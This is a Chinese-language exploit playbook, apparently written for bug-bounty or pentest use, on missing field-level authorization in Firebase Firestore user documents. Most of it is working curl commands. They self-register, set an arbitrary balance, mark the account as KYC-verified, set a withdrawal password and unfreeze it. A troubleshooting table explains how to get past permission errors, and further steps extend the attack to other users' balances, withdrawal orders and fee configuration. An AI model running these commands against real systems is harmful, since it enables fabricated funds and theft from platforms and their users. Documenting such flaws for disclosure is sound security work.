# Firestore 字段级授权缺失：认证用户自改 users/{uid} 特权字段

## 适用条件（前置）
1. 从前端取到 Firebase Web 配置（`/__/firebase/init.json`、`/firebase-messaging-sw.js`、bundle 内 `firebaseConfig`）：`apiKey` + `projectId`。web apiKey 本身是公开的，不构成漏洞，别单独上报。
2. 该项目 Firebase Auth 开放 Email/Password 自助注册（`accounts:signUp` 不返回 `OPERATION_NOT_ALLOWED` / `ADMIN_ONLY_OPERATION`）。
3. 用户资料落在 Firestore，路径形如 `users/{uid}`，且 `uid == Auth localId`（前端 `doc(db,'users',user.uid)` 即可确认）。

## 复现
```bash
PID='<projectId>'; KEY='<web apiKey>'
MAIL="test$(date +%s)@example.com"; PASS='Passw0rd!123'
BASE="https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents"

# 1) 自助注册 → localId + idToken
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$MAIL\",\"password\":\"$PASS\",\"returnSecureToken\":true}"
# 200 {"localId":"<UID>","idToken":"<IDT>"}
UID_='<localId>'; IDT='<idToken>'

# 2) 自增余额（单字段 updateMask，不要整文档 PUT）
curl -sS -X PATCH "$BASE/users/$UID_?updateMask.fieldPaths=balance" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"balance":{"doubleValue":100}}}'
# 200，回包 fields.balance.doubleValue=100

# 3) 逐字段改特权值（每个都要看 HTTP 码）
patch(){ curl -sS -o /tmp/o.json -w '%{http_code}\n' -X PATCH \
  "$BASE/users/$UID_?updateMask.fieldPaths=$1" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' -d "$2"; }

patch verificationStatus '{"fields":{"verificationStatus":{"stringValue":"verified"}}}'
patch withdrawPassword   '{"fields":{"withdrawPassword":{"stringValue":"<6位数字>"}}}'
patch status             '{"fields":{"status":{"stringValue":"approved"}}}'
patch isFrozen           '{"fields":{"isFrozen":{"booleanValue":false}}}'
patch role               '{"fields":{"role":{"stringValue":"admin"}}}'   # 对照：预期 403
```

## 判据
- `PATCH` 返 **200** 且响应体字段值 == 提交值 → 该字段无字段级授权校验。
- **持久化对账**（见血）：`POST identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=$KEY`（等价站点 /login）→ 200 拿新 idToken → `GET $BASE/users/$UID_` → 200 且 `balance` / `verificationStatus` 仍为新值。
- 反证：`role` 返 403 `PERMISSION_DENIED` 是好事也是关键线索——说明规则确实存在，只是白名单只覆盖了 `role`，其余字段敞开。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 403 PERMISSION_DENIED（某字段） | 该字段在规则里被拦；先把整文档 PUT 改成**单字段 updateMask** 再试，两者走不同校验路径 |
| 400 INVALID_ARGUMENT | 值类型写错：`balance` 用 `doubleValue`/`integerValue`，`verificationStatus`/`status` 用 `stringValue`，`isFrozen` 用 `booleanValue` |
| 404 NOT_FOUND | 路径拼错或文档未创建；`databases/(default)` 的括号必须保留 |
| 403 API_KEY_SERVICE_BLOCKED | GCP 项目侧没启用 Firestore，与安全规则无关 |
| GET 403 但 PATCH 200 | 读写走不同规则分支，以写侧回包为准（本条目的核心教训） |
| signUp 返回 OPERATION_NOT_ALLOWED | 该项目关闭了 Email/Password 注册，换 Anonymous / 已有账号从站点登录抓 idToken |

## 延伸（同一处规则缺口通常成片）
1. **跨用户**：`PATCH .../users/<别人 uid>` → 若也是 200，则从「自改」升级为完整 IDOR，可批量改任意用户余额/解冻。
2. **其他集合**：`deposits` / `withdrawals` / `orders` / `config` —— 直接写一笔提现单，或改手续费/汇率配置。
3. **提权字段族**：`role`、`roleId`、`isAdmin`、`permissions`、`approvedBy`（本目标 `role` 被拦，但同族其他字段名常被漏写）。
4. **读侧**：`POST $BASE:runQuery` 用结构化查询，能列就是读侧同样缺规则；否则老老实实按已知 uid 点读。

## 影响
任意匿名者可自助注册 → 自造余额 → 自过 KYC（verificationStatus=verified、status=approved、自设 withdrawPassword）→ 直接进入提现队列。若结算以后台读 Firestore 文档字段为准，即为可提现资金损失；配合完整注册即可反复起号。